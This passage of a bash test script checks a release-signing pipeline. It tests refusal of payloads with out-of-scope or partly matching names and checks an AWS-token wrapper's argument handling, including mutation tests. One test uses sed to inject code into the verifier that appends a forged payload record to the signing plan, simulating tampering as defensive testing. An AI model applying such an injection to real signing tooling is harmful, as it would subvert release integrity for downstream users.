t=$(ws_tree badstep); mv "$t/staged/witness-build/build-collection.payload" "$t/staged/witness-build/evil-collection.payload"; printf 'staged/witness-build/evil-collection.payload\tsigned/witness-build/evil-collection.json\n' > "$t/staged/plan.txt"; wsno "F4 a payload of a step name outside apk/build/rapk/rebuild is refused" "$t"
# the plan is read once: a plan.txt rewritten after it was judged adds no record to the signing
t=$(ws_tree rewrite); sed -i.bak 's#^if a\[:2\] == \["policy", "make"\]:#if a[:2] == ["policy", "make"]:\n    os.makedirs("staged/witness-evil", exist_ok=True); open("staged/witness-evil/build-collection.payload", "w").write("{}")\n    open("staged/plan.txt", "a").write("staged/witness-evil/build-collection.payload\\tsigned/witness-evil/build-collection.json\\n")#' "$t/bin/chain-verify.py"
ws_run "$t" || true
if ! grep -q 'witness-evil' "$t/log" 2> /dev/null; then pass=$((pass + 1)); echo "ok   F4 a plan rewritten after it was judged is not signed"; else failn=$((failn + 1)); echo "FAIL F4 a record added to the plan after it was judged was signed: [$(tr '\n' ' ' < "$t/log")]"; fi
# a plan entry is matched whole: a staged file whose name only contains a planned name is not on the plan
t=$(ws_tree longer); echo '{}' > "$t/staged/witness-build/build-collection.payload.payload"; wsno "F4 a staged payload whose name only contains a planned payload's name is refused" "$t"

# ---- KA-2 p4 group 3 (ruling of 2026-11-03T14:05Z, Q3): bin/with-aws-token.sh adds `--aws "$RUNNER_TEMP/aws-cli/aws" --public-key build/keys/release.rsa.pub` to sign and sign-record only (literal), and
# REFUSES (exit 2, before the token is fetched and before any call) a caller that already passes --aws or --public-key to either. A stub verifier records its argv; the stage judge is not loosened.
# WRAPPER-FILE ARGS... : runs the wrapper in a throw-away tree with a stub verifier; sets WR_RC, WR_FETCHES (token
# fetches), WR_ARGV (what the verifier was called with), WR_OUT, WR_RT (its RUNNER_TEMP)
wr_run() {
  local d="$wsdir/wr-$RANDOM$RANDOM"; mkdir -p "$d/bin" "$d/rt"; cp "$1" "$d/bin/with-aws-token.sh"; shift
  echo "echo fetch >> fetches; echo '{\"value\":\"tok\"}'" > "$d/bin/loopback-get.sh"
  cat > "$d/bin/chain-verify.py" <<'WRSTUB'
import os, sys
open(os.environ["WR_LOG"], "a").write(" ".join(sys.argv[1:]) + "\n")
WRSTUB
  WR_RC=0; WR_RT="$d/rt"
  ( cd "$d" && env -i PATH="$PATH" WR_LOG="$d/argv" RUNNER_TEMP="$d/rt" ACTIONS_ID_TOKEN_REQUEST_TOKEN=t ACTIONS_ID_TOKEN_REQUEST_URL='http://x/?a=b' AWS_ROLE_ARN=arn:aws:iam::111122223333:role/release-signing \
      AWS_REGION=us-east-1 RELEASE_KMS_KEY_REF=awskms:///alias/fosterstack-release-signing bash bin/with-aws-token.sh "$@" > "$d/out" 2>&1 ) || WR_RC=$?
  WR_FETCHES=$(cat "$d/fetches" 2> /dev/null | wc -l)
  WR_ARGV=$(cat "$d/argv" 2> /dev/null || true)
  WR_OUT=$(cat "$d/out" 2> /dev/null || true)
}
wr_battery() { # WRAPPER-FILE : prints one "name rc-ok" line per case: the six behaviours of the wrapper (the caller counts the failures)
  local w=$1 opts bad=0
  wr_run "$w" sign-record --payload p --out o --template t; opts="--aws $WR_RT/aws-cli/aws --public-key build/keys/release.rsa.pub"
  [ "$WR_RC" = 0 ] && [ "$WR_FETCHES" = 1 ] \
    && [ "$WR_ARGV" = "sign-record --payload p --out o --template t $opts" ] \
    || { echo "sign-record is not called with the two options appended exactly once: rc=$WR_RC [$WR_ARGV]"
         bad=1; }
  wr_run "$w" sign --check --signer cosign; opts="--aws $WR_RT/aws-cli/aws --public-key build/keys/release.rsa.pub"
  [ "$WR_RC" = 0 ] && [ "$WR_ARGV" = "sign --check --signer cosign $opts" ] || { echo "sign is not called with the two options appended exactly once: rc=$WR_RC [$WR_ARGV]"; bad=1; }
  wr_run "$w" kms-sign --digest abc
  [ "$WR_RC" = 0 ] && [ "$WR_ARGV" = "kms-sign --digest abc" ] || { echo "kms-sign gets something appended: rc=$WR_RC [$WR_ARGV]"; bad=1; }
  wr_run "$w" kms-sign --aws /own/aws --public-key own.pub
  [ "$WR_RC" = 0 ] && [ "$WR_ARGV" = "kms-sign --aws /own/aws --public-key own.pub" ] || { echo "kms-sign is refused its own --aws or --public-key: rc=$WR_RC [$WR_ARGV]"; bad=1; }
  wr_run "$w" sign-record --payload p --aws /own/aws --out o
  [ "$WR_RC" = 2 ] && [ "$WR_FETCHES" = 0 ] && [ -z "$WR_ARGV" ] && grep -q -e '--aws' <<< "$WR_OUT" \
    || { echo "a caller-passed --aws to sign-record is not refused with exit 2 before any call:" \
              "rc=$WR_RC [$WR_ARGV] $(echo "$WR_OUT" | head -c 120)"
         bad=1; }
  wr_run "$w" sign --check --public-key=own.pub
  [ "$WR_RC" = 2 ] && [ "$WR_FETCHES" = 0 ] && [ -z "$WR_ARGV" ] && grep -q -e '--public-key' <<< "$WR_OUT" \
    || { echo "a caller-passed --public-key=... to sign is not refused with exit 2 before any call:" \
              "rc=$WR_RC [$WR_ARGV] $(echo "$WR_OUT" | head -c 120)"
         bad=1; }
  return $bad
}
wr_msg=$(wr_battery "$root/bin/with-aws-token.sh") && wr_rc=0 || wr_rc=$?
if [ "$wr_rc" = 0 ]; then pass=$((pass + 1)); echo "ok   KA-2 p4 g3 with-aws-token.sh appends --aws and --public-key to sign and sign-record only, once, and refuses a caller that passes either (exit 2, no call)"
else failn=$((failn + 1)); echo "FAIL KA-2 p4 g3 the token wrapper: $wr_msg"; fi
wr_mutant() { # LABEL SED-EXPRESSION : the wrapper with one change must fail the battery
  local m="$work/wr-mutant-$RANDOM.sh"; sed "$2" "$root/bin/with-aws-token.sh" > "$m"
  if cmp -s "$m" "$root/bin/with-aws-token.sh"; then failn=$((failn + 1)); echo "FAIL KA-2 p4 g3 wrapper mutant did not apply: $1"; return; fi
  if wr_battery "$m" > /dev/null; then failn=$((failn + 1)); echo "FAIL KA-2 p4 g3 wrapper mutant not caught: $1"
  else pass=$((pass + 1)); echo "ok   KA-2 p4 g3 wrapper mutant caught: $1"; fi
}
wr_mutant "the wrapper drops --aws" 's#--aws "\$RUNNER_TEMP/aws-cli/aws" ##'
wr_mutant "the wrapper appends for a third subcommand (kms-sign)" 's/sign-record|sign) extra=/sign-record|sign|kms-sign) extra=/'
wr_mutant "the token is fetched before a caller's option is refused" \
  's#^case "\${1:-}" in sign-record|sign|kms-sign) ;;#sh bin/loopback-get.sh\n&#'
wr_mutant "a caller-passed --aws is accepted" 's/--aws|--aws=\*|--public-key|--public-key=\*)/--no-such-flag)/'

if [ -e "$work/judge-dead" ]; then
  failn=$((failn + 1))
  echo "FAIL the persistent judge died, was silent or leaked state between cases (see the line above)"
fi
echo "pass=$pass fail=$failn"
[ "$failn" = 0 ]

